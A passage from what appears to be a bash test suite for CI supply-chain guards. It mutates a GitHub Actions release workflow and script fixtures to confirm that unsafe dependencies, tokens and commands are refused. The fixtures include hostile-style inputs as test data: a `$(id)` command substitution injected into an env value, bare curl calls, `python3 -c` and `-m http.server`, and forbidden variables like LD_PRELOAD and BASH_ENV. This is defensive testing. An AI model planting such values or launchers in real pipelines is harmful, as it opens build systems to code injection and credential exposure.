    if needs("build-apk"): bad.append("build-apk needs %s; Build needs nothing (it must run in snapshot mode, where verify is skipped)" % needs("build-apk"))
    if "verify" in needs("build-assemble") or "verify" in needs("build-apk"): bad.append("Build needs verify (a skipped verify would skip Build in snapshot mode)")
    gate = str((jobs.get("build-apk") or {}).get("if", ""))
    if "needs.verify" in gate or "dry-run" in gate or "workflow_dispatch" in gate or "refs/heads" in gate: bad.append("the build-apk gate names needs.verify, a dry run, a dispatch or a branch")
    if "inputs.mode == 'snapshot'" not in gate or "startsWith(github.ref, 'refs/tags/v')" not in gate: bad.append("the build-apk gate must hold inputs.mode == 'snapshot' or a v tag ref")
    if sorted(needs("sign")) != ["build-assemble", "compare", "scan", "verify"]: bad.append("sign must need exactly build-assemble, verify, compare and scan (sign must need compare, sign must need scan), found %s" % needs("sign"))
    def reaches_compare(j, seen=()):
        return any(x == "compare" or (x not in seen and reaches_compare(x, seen + (j,))) for x in needs(j))
    for j in ("sign", "sign-check"):
        if j in jobs and "compare" in jobs and not reaches_compare(j): bad.append("%s is reachable without passing compare: the identity token is held only after compare" % j)
for j in SNAPSHOT_ONLY:
    if j in jobs and str(jobs[j].get("if", "")).strip() != "${{ inputs.mode == 'snapshot' }}": bad.append("%s does not run in snapshot mode only" % j)
for j in NO_CREDENTIAL:
    jb = jobs.get(j) or {}
    if jb.get("permissions") != {"contents": "read"} or jb.get("environment") or jb.get("secrets") or "secrets." in str(jb) or "id-token" in str(jb):
        bad.append("%s is exempt from the gate and holds a credential, an environment or a permission beyond contents: read" % j)
if "build" in jobs: bad.append("a job named build is back (Build is build-apk and build-assemble)")
print("; ".join(bad) or "ok"); sys.exit(1 if bad else 0)
PY
tg() { local rc=0 out; out=$(python3 "$work/tagguard.py" "$2") || rc=$?
  if { [ "$1" = ok ] && [ "$rc" = 0 ]; } || { [ "$1" = caught ] && [ "$rc" != 0 ] && grep -Fq -- "$4" <<< "$out"; }; then pass=$((pass + 1)); echo "ok   $3${out:+ ($out)}"; else failn=$((failn + 1)); echo "FAIL $3 -> $out"; fi; }
tg ok "$root/.github/workflows/release.yml" "AC2 release.yml: verify is the first job, holds read rights only, and every job of the tag path needs it, directly or through its needs"
# rewrite NAME PYTHON-EDIT : a copy of the real release.yml, edited as parsed text ($t) by the snippet, which must change it
tgmut() { # tgmut NAME LABEL WORD EDIT
  cp "$root/.github/workflows/release.yml" "$work/rel-$1.yml"
  python3 - "$work/rel-$1.yml" "$4" <<'PY' || { failn=$((failn + 1)); echo "FAIL $2: the mutation did not apply"; return 0; }
import sys
p = sys.argv[1]; t = open(p).read(); n = t
exec(sys.argv[2])
assert n != t, "no change"
open(p, "w").write(n)
PY
  tg caught "$work/rel-$1.yml" "AC2 mutation: $2 is caught" "$3"
}
tgmut buildneedsverify "build-apk with needs verify" "Build needs" 'L = t.split("\n"); i = L.index("  build-apk:"); L.insert(i + 1, "    needs: verify"); n = "\n".join(L)'
tgmut signnoverify "sign without verify in its needs" "sign must need exactly" 'n = t.replace("    needs: [build-assemble, compare, scan, verify]\n", "    needs: [build-assemble, compare, scan]\n", 1)'
tgmut signnocompare "sign without compare in its needs" "sign must need compare" 'n = t.replace("    needs: [build-assemble, compare, scan, verify]\n", "    needs: [build-assemble, scan, verify]\n", 1)'
tgmut signnoscan "sign without scan in its needs" "sign must need scan" 'n = t.replace("    needs: [build-assemble, compare, scan, verify]\n", "    needs: [build-assemble, compare, verify]\n", 1)'
tgmut gateverify "a build-apk gate that names needs.verify" "build-apk gate names" 'n = t.replace("    if: ${{ inputs.mode == \x27snapshot\x27 || startsWith(github.ref, \x27refs/tags/v\x27) }}\n    runs-on: ${{ matrix.runner }}", "    if: ${{ !cancelled() && (inputs.mode == \x27snapshot\x27 || needs.verify.result == \x27success\x27 || startsWith(github.ref, \x27refs/tags/v\x27)) }}\n    runs-on: ${{ matrix.runner }}", 1)'
tgmut checkgone "check no longer reaching verify (check-govulncheck needs dropped)" "does not need verify" 'L = t.split("\n"); i = L.index("  check-govulncheck:"); k = next(x for x in range(i + 1, len(L)) if L[x].startswith("    needs:")); del L[k]; n = "\n".join(L)'
tgmut nopush "a branch push as a second trigger" "tag push and workflow_call only" 'n = t.replace("tags:", "branches: [main]\n    tags:", 1)'
tgmut veridtoken "verify holding an identity token" "verify must hold exactly" 'import re; n = re.sub(r"(\n  verify:\n(?:.*\n)*?    permissions:\n)", r"\1      id-token: write\n", t, count=1)'
tgmut verienv "verify running in an environment" "verify holds an environment" 'import re; n = re.sub(r"(\n  verify:\n)", r"\1    environment: release\n", t, count=1)'
tgmut verineeds "verify needing another job" "verify needs another job" 'import re; n = re.sub(r"(\n  verify:\n)", r"\1    needs: build-apk\n", t, count=1)'
tgmut snaprebuild "rebuild-apk without its snapshot-only condition" "does not run in snapshot mode only" 'import re; n = re.sub(r"(\n  rebuild-apk:\n(?:.*\n)*?)    if:[^\n]*\n", r"\1", t, count=1)'
tgmut govuln-token "check-govulncheck, a job with no credential, holding an identity token" "exempt from the gate" 'i = t.index("\n  check-govulncheck:\n"); j = t.index("      contents: read\n", i); n = t[:j] + "      contents: read\n      id-token: write\n" + t[j + len("      contents: read\n"):]'
tgmut govuln-env "check-govulncheck, a job with no credential, running in an environment" "exempt from the gate" 'i = t.index("\n  check-govulncheck:\n"); n = t[:i] + "\n  check-govulncheck:\n    environment: release\n" + t[i + len("\n  check-govulncheck:\n"):]'

# ---- PR 1b (judge exceptions): (A) reviewed exact-text exceptions, (B) ambient env names, (C) the path-named deny test at command position only.
# REQ-CHAIN-001-AC1 (listed-script clause), REQ-CHAIN-004-AC2 (the wrapped command runs as plain bash SCRIPT ARGS), REQ-CHAIN-004-AC8 (GH_TOKEN through the step's env), REQ-CHAIN-004-AC3 (--go-archive archive/go).
DEF='D=lambda l,c=1,w="x":{"rule":"deny","line":l,"count":c,"why":w};'
export WT='timeout 540 bash "$@"'
wfix() { # wfix NAME [more script lines] : bin/witnessed.sh with an invented `timeout 540` line and its one witness-target exception
  local d; d=$(mk "$1")
  printf '#!/usr/bin/env bash\nset -euo pipefail\nwitness run -a environment,material -- timeout 540 bash "$@"\n%b' "${2:-}" > "$d/bin/witnessed.sh"
  edit_spec "$d" 'import os;rows["bin/witnessed.sh"]={"path":"bin/witnessed.sh","tools":["timeout","bash"],"signs":"other","reason":"the Witness wrapper","runs":[],"exceptions":[{"rule":"witness-target","text":os.environ["WT"],"why":"fixture wrapper line"}]}'
  echo "$d"
}
d=$(wfix x_ok); expm ok "$d" - "exception: witness run -- timeout 540 bash \"\$@\" with a witness-target exception for exactly that text and tools timeout, bash"
d=$(wfix x_none); edit_spec "$d" 'del rows["bin/witnessed.sh"]["exceptions"]'; expm caught "$d" 'witness run' "exception: the same script without the exception entry is refused (the finding is real)"
d=$(wfix x_exec 'exec bash "$@"\n'); edit_spec "$d" 'rows["bin/witnessed.sh"]["tools"].append("exec")'; expm caught "$d" 'launches another program' "exception: the same script with exec bash \"\$@\" added stays refused (launcher; the witness-target exception covers its own span only)"
d=$(wfix x_stale); edit_spec "$d" 'rows["bin/witnessed.sh"]["exceptions"][0]["text"]+="x"'; expm caught "$d" 'stale' "exception: the exception text changed by one character is a stale-entry error"
d=$(wfix x_rule); edit_spec "$d" 'rows["bin/witnessed.sh"]["exceptions"][0]["rule"]="launcher"'; expm caught "$d" 'exception' "exception: the right text under another rule waives nothing"
d=$(wfix x_second 'witness run -a environment,material -- timeout 540 bash "$@"\n'); expm caught "$d" 'witness run' "exception: a second identical witness-target text elsewhere stays a finding (an entry waives one occurrence)"
d=$(wfix x_diff 'witness run -a environment,material -- timeout 541 bash "$@"\n'); expm caught "$d" 'witness run' "exception: a different witness-target text stays a finding"
d=$(wfix x_nowhy); edit_spec "$d" 'rows["bin/witnessed.sh"]["exceptions"][0]["why"]=""'; expm caught "$d" 'exceptions' "exception: an empty why is an error"
d=$(wfix x_blankwhy); edit_spec "$d" 'rows["bin/witnessed.sh"]["exceptions"][0]["why"]="  "'; expm caught "$d" 'exceptions' "exception: a blank why is an error"
d=$(wfix x_whymiss); edit_spec "$d" 'del rows["bin/witnessed.sh"]["exceptions"][0]["why"]'; expm caught "$d" 'exceptions' "exception: an entry without a why key is an error"
d=$(wfix x_extra); edit_spec "$d" 'rows["bin/witnessed.sh"]["exceptions"][0]["name"]="x"'; expm caught "$d" 'exceptions' "exception: an entry with a fourth key is an error"
d=$(wfix x_badrule); edit_spec "$d" 'rows["bin/witnessed.sh"]["exceptions"][0]["rule"]="env"'; expm caught "$d" 'exceptions' "exception: a rule outside the closed list is an error"
d=$(wfix x_notext); edit_spec "$d" 'rows["bin/witnessed.sh"]["exceptions"][0]["text"]=""'; expm caught "$d" 'exceptions' "exception: an empty text is an error"
d=$(wfix x_numtext); edit_spec "$d" 'rows["bin/witnessed.sh"]["exceptions"][0]["text"]=540'; expm caught "$d" 'exceptions' "exception: a text that is not a string is an error"
d=$(wfix x_strentry); edit_spec "$d" 'rows["bin/witnessed.sh"]["exceptions"]=["timeout 540 bash"]'; expm caught "$d" 'exceptions' "exception: an entry that is not an object is an error"
d=$(wfix x_notlist); edit_spec "$d" 'rows["bin/witnessed.sh"]["exceptions"]={"rule":"witness-target"}'; expm caught "$d" 'exceptions' "exception: exceptions that is not a list is an error"
d=$(wfix x_dup); edit_spec "$d" 'rows["bin/witnessed.sh"]["exceptions"].append(dict(rows["bin/witnessed.sh"]["exceptions"][0]))'; expm caught "$d" 'exceptions' "exception: a duplicate entry is an error"
d=$(wfix x_unused); edit_spec "$d" "$DEF"'rows["bin/witnessed.sh"]["exceptions"].append(D("set -euo pipefail"))'; expm caught "$d" 'waives nothing' "exception: an entry whose text is in the file but waives no finding of its rule is an error"
d=$(wfix x_launch 'exec bash "$@"\n'); edit_spec "$d" 'rows["bin/witnessed.sh"]["tools"].append("exec"); rows["bin/witnessed.sh"]["exceptions"].append({"rule":"launcher","text":"exec bash \"$@\"","why":"REQ-CHAIN-004-AC2"})'; expm ok "$d" - "exception: a launcher exception waives exec bash at its command position"
d=$(wfix x_launch2 'exec bash "$@"\nexec bash "$@"\n'); edit_spec "$d" 'rows["bin/witnessed.sh"]["tools"].append("exec"); rows["bin/witnessed.sh"]["exceptions"].append({"rule":"launcher","text":"exec bash \"$@\"","why":"REQ-CHAIN-004-AC2"})'; expm caught "$d" 'launches another program' "exception: a second exec bash stays a finding"
d=$(wfix x_eval 'sed -n 1p f\n'); edit_spec "$d" 'rows["bin/witnessed.sh"]["exceptions"].append({"rule":"evaluator","text":"sed -n 1p f","why":"reads one line"})'; expm caught "$d" 'sed' "exception: an evaluator exception does not waive the deny finding of the same word (separate rule)"
d=$(wfix x_eval2 'sed -n 1p f\n'); edit_spec "$d" "$DEF"'rows["bin/witnessed.sh"]["exceptions"] += [{"rule":"evaluator","text":"sed -n 1p f","why":"reads one line"},D("sed -n 1p f")]'; expm ok "$d" - "exception: evaluator and deny exceptions together waive sed -n"
cat > "$FXDIR/FXD_22" <<'FXEOF'
curl -sf x\n
FXEOF
FXD_22=$(cat "$FXDIR/FXD_22")
cat > "$FXDIR/FXD_21" <<'FXEOF'
rows["bin/witnessed.sh"]["exceptions"].append(D("curl -sf x"))
FXEOF
FXD_21=$(cat "$FXDIR/FXD_21")
cat > "$FXDIR/FXD_20" <<'FXEOF'
exception: a deny exception waives one bare curl
FXEOF
FXD_20=$(cat "$FXDIR/FXD_20")
d=$(wfix x_deny "$FXD_22"); edit_spec "$d" "$DEF""$FXD_21"; expm ok "$d" - "$FXD_20"
cat > "$FXDIR/FXD_19" <<'FXEOF'
curl -sf x\ncurl -sf y\n
FXEOF
FXD_19=$(cat "$FXDIR/FXD_19")
cat > "$FXDIR/FXD_18" <<'FXEOF'
rows["bin/witnessed.sh"]["exceptions"].append(D("curl -sf x"))
FXEOF
FXD_18=$(cat "$FXDIR/FXD_18")
cat > "$FXDIR/FXD_17" <<'FXEOF'
curl
FXEOF
FXD_17=$(cat "$FXDIR/FXD_17")
cat > "$FXDIR/FXD_16" <<'FXEOF'
exception: a second bare curl stays a finding
FXEOF
FXD_16=$(cat "$FXDIR/FXD_16")
d=$(wfix x_deny2 "$FXD_19"); edit_spec "$d" "$DEF""$FXD_18"; expm caught "$d" "$FXD_17" "$FXD_16"
d=$(wfix x_sname 'echo bin/helper.py\n'); edit_spec "$d" 'rows["bin/witnessed.sh"]["exceptions"].append({"rule":"script-name","text":"bin/helper.py","why":"a message"})'; expm ok "$d" - "exception: a script-name exception waives a named script"
d=$(wfix x_sname2 'echo bin/helper.py\n'); expm caught "$d" 'helper.py' "exception: the same named script without the exception is refused"
d=$(wfix x_env 'echo "${PATH:=/x}"\n'); edit_spec "$d" "$DEF"'rows["bin/witnessed.sh"]["exceptions"].append(D("echo \"${PATH:=/x}\""))'; expm caught "$d" 'PATH' "exception: no exception rule waives an env-setting finding (env_mentions is the only way)"
# (B) ambient env names
afix() { # afix NAME : witnessed.sh + a stage script that runs bin/read-token.py (reads GH_TOKEN from its own environment) + a step that passes GH_TOKEN
  local d; d=$(wfix "$1" 'unset GH_TOKEN\n')
  printf '#!/usr/bin/env bash\nset -euo pipefail\npython3 bin/read-token.py run\nunset GH_TOKEN\n' > "$d/bin/stage-apk.sh"
  printf '#!/usr/bin/env python3\nimport os\ntok = os.environ.get("GH_TOKEN", "")\n' > "$d/bin/read-token.py"
  edit_spec "$d" 'rows["bin/stage-apk.sh"]={"path":"bin/stage-apk.sh","tools":["python3"],"signs":False,"runs":["bin/read-token.py"],"reads_env":["GH_TOKEN"]}; rows["bin/witnessed.sh"]["reads_env"]=["GH_TOKEN"]; rows["bin/read-token.py"]={"path":"bin/read-token.py","tools":[],"signs":False,"runs":[],"reads_env":["GH_TOKEN"]}'
  printf '[{"name":"GH_TOKEN","script":"bin/read-token.py","why":"REQ-CHAIN-004-AC8"},{"name":"GH_TOKEN","script":"bin/witnessed.sh","why":"REQ-CHAIN-004-AC8"},{"name":"GH_TOKEN","script":"bin/stage-apk.sh","why":"REQ-CHAIN-004-AC8"}]' > "$d/.ambient.json"
  printf 'jobs:\n  j:\n    steps:\n      - name: apk\n        env:\n          GH_TOKEN: ${{ github.token }}\n        run: bash bin/witnessed.sh apk bin/stage-apk.sh\n' > "$d/.github/workflows/stage-verify.yml"
  gen "$d"; echo "$d"
}
d=$(afix y_ok); expm ok "$d" - "REQ-CHAIN-004-AC8 ambient: GH_TOKEN passed to the Witness step, listed ambient for bin/read-token.py that the step reaches through bin/stage-apk.sh"
d=$(afix y_none); rm "$d/.ambient.json"; gen "$d"; expm caught "$d" 'GH_TOKEN' "ambient: the same step without the ambient entry is refused"
d=$(afix y_empty); printf '[]' > "$d/.ambient.json"; gen "$d"; expm caught "$d" 'GH_TOKEN' "ambient: an empty ambient_env list is the same as none"
d=$(afix y_wrongscript); printf '#!/usr/bin/env python3\nimport os\ntok = os.environ.get("GH_TOKEN", "")\n' > "$d/bin/other.py"; printf '[{"name":"GH_TOKEN","script":"bin/other.py","why":"REQ-CHAIN-004-AC8"}]' > "$d/.ambient.json"; edit_spec "$d" 'rows["bin/other.py"]={"path":"bin/other.py","tools":[],"signs":False,"runs":[],"reads_env":["GH_TOKEN"]}'; expm caught "$d" 'ambient only for' "ambient: an entry whose script is not one the step runs (or reaches) is refused"
d=$(afix y_noreads); edit_spec "$d" 'del rows["bin/read-token.py"]["reads_env"]'; expm caught "$d" 'reads_env' "ambient: the script's row without reads_env is refused"
d=$(afix y_noreads2); edit_spec "$d" 'rows["bin/read-token.py"]["reads_env"]=["OTHER"]'; expm caught "$d" 'reads_env' "ambient: reads_env that does not list the name is refused"
d=$(afix y_noreads3); edit_spec "$d" 'rows["bin/read-token.py"]["reads_env"]="GH_TOKEN"'; expm caught "$d" 'reads_env' "ambient: reads_env that is not a list is refused"
d=$(afix y_stalereads); printf '#!/usr/bin/env python3\nimport os\n' > "$d/bin/read-token.py"; gen "$d"; expm caught "$d" 'reads_env' "ambient: reads_env naming a variable the script never mentions is refused"
d=$(afix y_nowhy); printf '[{"name":"GH_TOKEN","script":"bin/read-token.py","why":""}]' > "$d/.ambient.json"; gen "$d"; expm caught "$d" 'ambient_env' "ambient: an empty why is an error"
d=$(afix y_extra); printf '[{"name":"GH_TOKEN","script":"bin/read-token.py","why":"x","also":"y"}]' > "$d/.ambient.json"; gen "$d"; expm caught "$d" 'ambient_env' "ambient: an entry with another key is an error"
d=$(afix y_notlist); printf '{"name":"GH_TOKEN"}' > "$d/.ambient.json"; gen "$d"; expm caught "$d" 'ambient_env' "ambient: ambient_env that is not a list is an error"
d=$(afix y_dup); printf '[{"name":"GH_TOKEN","script":"bin/read-token.py","why":"a"},{"name":"GH_TOKEN","script":"bin/read-token.py","why":"b"}]' > "$d/.ambient.json"; gen "$d"; expm caught "$d" 'ambient_env' "ambient: a duplicate entry is an error"
d=$(afix y_unlisted); printf '[{"name":"GH_TOKEN","script":"bin/nowhere.py","why":"x"}]' > "$d/.ambient.json"; gen "$d"; expm caught "$d" 'ambient_env' "ambient: a script that is not a listed row is an error"
for nm in PATH BASH_ENV GITHUB_TOKEN LD_PRELOAD PYTHONPATH NODE_OPTIONS; do
  d=$(afix "y_forbid_$nm"); printf '[{"name":"%s","script":"bin/read-token.py","why":"x"}]' "$nm" > "$d/.ambient.json"
  edit_spec "$d" 'rows["bin/read-token.py"]["reads_env"]=["'"$nm"'"]'
  printf 'jobs:\n  j:\n    steps:\n      - name: apk\n        env:\n          %s: x\n        run: bash bin/witnessed.sh apk bin/stage-apk.sh\n' "$nm" > "$d/.github/workflows/stage-verify.yml"
  expm caught "$d" "$nm" "ambient: the forbidden name $nm listed ambient (with reads_env) is still refused"
done
d=$(afix y_otherstep); printf 'jobs:\n  j:\n    steps:\n      - name: apk\n        env:\n          GH_TOKEN: ${{ github.token }}\n        run: bash bin/witnessed.sh apk bin/stage-apk.sh\n      - name: other\n        env:\n          GH_TOKEN: ${{ github.token }}\n        run: bash bin/build-stage.sh apk\n' > "$d/.github/workflows/stage-verify.yml"; expm caught "$d" 'GH_TOKEN' "ambient: the name declared in a second step that runs a different script (not reaching bin/read-token.py) is refused"
d=$(afix y_secret); printf 'jobs:\n  j:\n    steps:\n      - name: apk\n        env:\n          GH_TOKEN: ${{ secrets.GH_PAT }}\n        run: bash bin/witnessed.sh apk bin/stage-apk.sh\n' > "$d/.github/workflows/stage-verify.yml"; expm caught "$d" 'GH_TOKEN' "ambient: an ambient name whose value is a secret is refused"
d=$(afix y_glue); printf 'jobs:\n  j:\n    steps:\n      - name: apk\n        env:\n          GH_TOKEN: ${{ github.token }}x\n        run: bash bin/witnessed.sh apk bin/stage-apk.sh\n' > "$d/.github/workflows/stage-verify.yml"; expm caught "$d" 'GH_TOKEN' "ambient: an ambient name whose value is an expression glued to text is refused"
d=$(afix y_cmd); printf 'jobs:\n  j:\n    steps:\n      - name: apk\n        env:\n          GH_TOKEN: $(id)\n        run: bash bin/witnessed.sh apk bin/stage-apk.sh\n' > "$d/.github/workflows/stage-verify.yml"; expm caught "$d" 'GH_TOKEN' "ambient: an ambient name whose value is a command substitution is refused"
d=$(afix y_v); printf 'jobs:\n  j:\n    steps:\n      - name: apk\n        env:\n          GH_TOKEN: ${{ github.token }}\n          V: x\n        run: bash bin/witnessed.sh apk bin/stage-apk.sh\n' > "$d/.github/workflows/stage-verify.yml"; expm caught "$d" 'env V is not read whole' "ambient: every OTHER declared name must still be read whole (the round-8 rule)"
d=$(afix y_unknown); printf 'jobs:\n  j:\n    steps:\n      - name: apk\n        env:\n          GH_PAT: ${{ github.token }}\n        run: bash bin/witnessed.sh apk bin/stage-apk.sh\n' > "$d/.github/workflows/stage-verify.yml"; expm caught "$d" 'GH_PAT' "ambient: a name that is not listed ambient (GH_PAT) is refused"
d=$(afix y_read); printf 'jobs:\n  j:\n    steps:\n      - name: apk\n        env:\n          GH_TOKEN: ${{ github.token }}\n        run: bash bin/witnessed.sh apk bin/stage-apk.sh "$GH_TOKEN"\n' > "$d/.github/workflows/stage-verify.yml"; expm ok "$d" - "ambient: control: an ambient name that the run line also reads whole is accepted"
# (C) the path-named deny test applies at COMMAND POSITION only
cfix() { # cfix NAME 'script lines' [tools-json] [runs-json]
  local d; d=$(mk "$1"); setfile "$d" bin/c.sh "#!/usr/bin/env bash\nset -euo pipefail\n$2\n"
  edit_spec "$d" 'rows["bin/c.sh"]={"path":"bin/c.sh","tools":'"${3:-[]}"',"signs":False,"runs":'"${4:-[]}"'}'; echo "$d"
}
d=$(cfix c_goarch 'echo --go-archive archive/go'); expm ok "$d" - "AC3 argument: --go-archive archive/go (last component go is on the deny list) is an argument, accepted when no such script exists"
d=$(cfix c_cp 'cp x archive/go'); expm ok "$d" - "argument: cp x archive/go is accepted"
d=$(cfix c_awkarg 'echo archive/awk'); expm ok "$d" - "argument: archive/awk as an argument is accepted"
d=$(cfix c_sedarg 'ls dist/sed'); expm ok "$d" - "argument: dist/sed as an argument is accepted"
d=$(cfix c_awk '/bin/awk x'); expm caught "$d" 'awk' "command position: /bin/awk x stays refused"
d=$(cfix c_awk_t '/bin/awk x' '["awk"]'); expm ok "$d" - "fixed path: /bin/awk x is judged as the bare awk when awk is in tools (REQ-CHAIN-001-AC1, cache#361: a literal /usr/bin|/bin|/usr/local/bin path is stricter than the bare name)"
d=$(cfix c_relawk 'archive/awk x'); expm caught "$d" 'awk' "command position: archive/awk x stays refused"
d=$(cfix c_env '/usr/bin/env x'); expm caught "$d" 'env' "command position: /usr/bin/env x stays refused"
d=$(cfix c_bash '/bin/bash bin/build-apk.sh' '["bash"]' '["bin/build-apk.sh"]'); expm ok "$d" - "fixed path: /bin/bash bin/build-apk.sh is judged as the bare bash: bash in tools and the script in runs"
d=$(cfix c_quoted '"/bin/sh" x'); expm caught "$d" 'sh' "command position: a quoted /bin/sh stays refused"
d=$(cfix c_pipe 'echo a | /usr/bin/awk 1'); expm caught "$d" 'awk' "command position: a path-named command after a pipe stays refused"
d=$(cfix c_go 'archive/go build' '["go"]'); expm caught "$d" 'by a path' "command position: archive/go build stays refused even with go in tools"
# ---- fixed-path commands and python isolation flags (REQ-CHAIN-001-AC1; cache#361: bin/archive-pull.sh names every tool by a literal absolute path and runs python3 -I -B) ----------------------------
# ACCEPTED: a literal /usr/bin/NAME, /bin/NAME or /usr/local/bin/NAME is judged exactly as the bare NAME when NAME is in the row's tools; python is handed only -I and -B (each at most once) before a listed script
d=$(cfix fp_mktemp '/usr/bin/mktemp -d x' '["mktemp"]'); expm ok "$d" - "fixed path: /usr/bin/mktemp with mktemp in tools"
d=$(cfix fp_rm '/bin/rm -rf x' '["rm"]'); expm ok "$d" - "fixed path: /bin/rm with rm in tools"
d=$(cfix fp_crane '/usr/local/bin/crane pull a b' '["crane"]'); expm ok "$d" - "fixed path: /usr/local/bin/crane with crane in tools"
d=$(cfix fp_subst 'x=$(/usr/bin/mktemp -d y)' '["mktemp"]'); expm ok "$d" - "fixed path inside a command substitution"
d=$(cfix py_ib '/usr/bin/python3 -I -B bin/build-apk.sh a --b c' '["python3"]' '["bin/build-apk.sh"]'); expm ok "$d" - "python3: -I -B before the listed script, the script's own arguments after it, by the fixed path"
d=$(cfix py_bi 'python3 -B -I bin/build-apk.sh a' '["python3"]' '["bin/build-apk.sh"]'); expm ok "$d" - "python3: -B -I (either order), bare name"
d=$(cfix py_i 'python3 -I bin/build-apk.sh' '["python3"]' '["bin/build-apk.sh"]'); expm ok "$d" - "python3: -I alone before the listed script"
d=$(cfix py_none 'python3 bin/build-apk.sh' '["python3"]' '["bin/build-apk.sh"]'); expm ok "$d" - "python3: no option (as before)"
# REFUSED: python3 with any other option or a combined/repeated flag, an unlisted script, stdin
pyx() { d=$(cfix "$1" "$2" '["python3"]' '["bin/build-apk.sh"]'); expm caught "$d" 'handed' "python3 refused: $3"; }
pyx py_c 'python3 -I -B -c pass' "-c"
pyx py_cfirst '/usr/bin/python3 -c pass' "-c, fixed path"
pyx py_m 'python3 -I -B -m http.server' "-m"
pyx py_s 'python3 -S bin/build-apk.sh' "-S"
pyx py_e 'python3 -I -E bin/build-apk.sh' "-E"
pyx py_ib_comb 'python3 -IB bin/build-apk.sh' "a combined -IB"
pyx py_ii 'python3 -I -I bin/build-apk.sh' "-I twice"
pyx py_bb 'python3 -B -B bin/build-apk.sh' "-B twice"
pyx py_other_after_flags 'python3 -I -B -u bin/build-apk.sh' "-u after the two flags"
pyx py_unlisted 'python3 -I -B bin/unlisted.py' "an unlisted script after -I -B"
pyx py_stdin 'python3 -I -B < bin/build-apk.sh' "stdin"
pyx py_nothing 'python3 -I -B' "no script"
pyx py_dash 'python3 -I -B - bin/build-apk.sh' "- (stdin) before the script"
pyx py_long '/usr/bin/python3 --version' "a long option"
# REFUSED: the fixed-path form needs NAME in tools, exactly the three directories, a plain name
d=$(cfix fp_notin '/usr/bin/mktemp -d x' '[]'); expm caught "$d" 'absolute path or built at run time' "fixed path: /usr/bin/mktemp with mktemp NOT in tools stays refused"
d=$(cfix fp_notin2 '/usr/bin/python3 -I -B bin/build-apk.sh' '[]' '["bin/build-apk.sh"]'); expm caught "$d" 'python3' "fixed path: /usr/bin/python3 with python3 NOT in tools stays refused"
d=$(cfix fp_otherdir '/opt/bin/mktemp -d x' '["mktemp"]'); expm caught "$d" 'absolute path or built at run time' "fixed path: /opt/bin outside the three directories"
d=$(cfix fp_sbin '/usr/sbin/mktemp -d x' '["mktemp"]'); expm caught "$d" 'absolute path or built at run time' "fixed path: /usr/sbin is not one of the three directories"
d=$(cfix fp_dots '/usr/bin/../bin/mktemp -d x' '["mktemp"]'); expm caught "$d" 'absolute path or built at run time' "fixed path: .. in the path"
d=$(cfix fp_dslash '/usr//bin/mktemp -d x' '["mktemp"]'); expm caught "$d" 'absolute path or built at run time' "fixed path: a doubled slash in the directory"
d=$(cfix fp_dslash2 '/usr/bin//mktemp -d x' '["mktemp"]'); expm caught "$d" 'absolute path or built at run time' "fixed path: a doubled slash before the name"
d=$(cfix fp_sub '/usr/bin/sub/mktemp -d x' '["mktemp"]'); expm caught "$d" 'absolute path or built at run time' "fixed path: a deeper directory"
d=$(cfix fp_var '/usr/bin/$N -d x' '["mktemp"]'); expm caught "$d" 'absolute path or built at run time' "fixed path: a variable as the name"
d=$(cfix fp_cs '/usr/bin/$(echo mktemp) -d x' '["mktemp"]'); expm caught "$d" 'absolute path or built at run time' "fixed path: a command substitution in the name"
d=$(cfix fp_brace '/usr/bin/${N} -d x' '["mktemp"]'); expm caught "$d" 'absolute path or built at run time' "fixed path: a braced variable as the name"
d=$(cfix fp_glob '/usr/bin/mk* -d x' '["mktemp"]'); expm caught "$d" 'absolute path or built at run time' "fixed path: a glob in the name"
d=$(cfix fp_quoted '"/usr/bin/mktemp" -d x' '["mktemp"]'); expm ok "$d" - "fixed path: a quoted literal is the same word"
d=$(cfix fp_env '/usr/bin/env x' '["env"]'); expm caught "$d" 'env' "fixed path: /usr/bin/env stays refused even with env in tools (a launcher)"
d=$(cfix fp_bashc '/bin/bash -c true' '["bash"]'); expm caught "$d" 'handed' "fixed path: /bin/bash -c stays refused even with bash in tools"
d=$(cfix fp_awk_prog '/bin/awk x' '[]'); expm caught "$d" 'awk' "fixed path: /bin/awk with awk NOT in tools stays refused"
# round 1 of the seats (433): a fixed-path command keeps every operand rule of the bare name; isolation flags do not change how the script's own arguments are judged; a function named by a path cannot replace the fixed program
# Fixture texts that name a download tool are DATA in the fixture data file beside this test (one tab-separated record per case: name, script text, tools-json, ok|caught, fragment, label), the tool names spelled in full.
# The file is read by run_fixtures below with `read`, never sourced, evaluated or run, and carries no execute bit (cache#433, the owner's approval of an honest rewrite).
FX="$root/bin/chain-sign-wiring-fixtures.txt"
run_fixtures() { # run_fixtures FILE : each record is one cfix + expm case
  local name body tools verdict frag label d
  while IFS=$'\t' read -r name body tools verdict frag label; do
    d=$(cfix "$name" "$body" "$tools"); expm "$verdict" "$d" "$frag" "$label"
  done < "$1"
}
cat > "$work/fx-guard.py" <<'PY'
import re, sys
fx, me = sys.argv[1:3]
rows = open(fx).read().split("\n")
assert rows[-1] == "", "the data file ends with a newline"
rows = rows[:-1]
assert rows and not rows[0].startswith("#!"), "no shebang: the file is not a script"
names = set()
for n, r in enumerate(rows, 1):
    f = r.split("\t")
    assert len(f) == 6, "line %d: %d fields, not 6" % (n, len(f))
    assert re.fullmatch(r"[a-z][a-z0-9_]*", f[0]) and f[0] not in names, "line %d: name %r" % (n, f[0]); names.add(f[0])
    assert f[3] in ("ok", "caught"), "line %d: verdict %r" % (n, f[3])
    assert f[1] and f[2] and f[4] and f[5], "line %d: an empty field" % n
# DEFAULT DENY: a line of this test that names the data file (the variable FX or its file name), anywhere but inside this heredoc, must be one of the exact whole lines below, and
# run_fixtures must be exactly the function below; a comment, a trailing comment, a second command or a different redirect is not on the list, so it fails
WORD = re.compile(r'(?<![A-Za-z0-9_])FX(?![A-Za-z0-9_])|fixtures\.txt')
ALLOWED = {
    'FX="$root/bin/chain-sign-wiring-fixtures.txt"',
    'if [ -f "$FX" ] && [ ! -x "$FX" ] && python3 "$work/fx-guard.py" "$FX" "${BASH_SOURCE[0]}"',
    'run_fixtures "$FX"',
    '  [ "$1" != o ] || { if FX="$m/f.txt" work="$work" bash -c "$fxg" > /dev/null 2>&1; then pass=$((pass + 1)); echo "ok   REQ-CHAIN-001-AC1 the data-file guard accepts $4"; else failn=$((failn + 1)); echo "FAIL REQ-CHAIN-001-AC1 the data-file guard refused $4"; fi; return; }',
    '  if FX="$m/f.txt" work="$work" bash -c "$fxg" > /dev/null 2>&1; then failn=$((failn + 1)); echo "FAIL REQ-CHAIN-001-AC1 the data-file guard accepted: $4"',
